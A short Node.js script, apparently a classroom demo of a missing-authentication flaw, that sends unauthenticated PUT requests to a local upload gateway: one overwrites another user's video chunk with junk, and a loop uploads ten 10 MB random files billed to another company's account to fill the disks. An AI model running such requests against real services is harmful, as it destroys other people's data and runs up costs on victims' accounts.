// Someone on the internet. No account, no key, nothing.
import crypto from 'node:crypto';

const GATEWAY = 'http://localhost:3000';

// Attack 1: overwrite Aman's real video with junk
let res = await fetch(`${GATEWAY}/upload/aman-app/vid_1/chunk_1`, {
  method: 'PUT',
  body: Buffer.from('this is not a lecture'),
});
console.log('Overwrite Aman\'s chunk_1:', res.status);

// Attack 2: fill the disks, billed to someone else's account
for (let i = 1; i <= 10; i++) {
  res = await fetch(`${GATEWAY}/upload/some-other-company/junk/file_${i}`, {
    method: 'PUT',
    body: crypto.randomBytes(10 * 1024 * 1024),
  });
  console.log(`Junk file ${i}:`, res.status);
}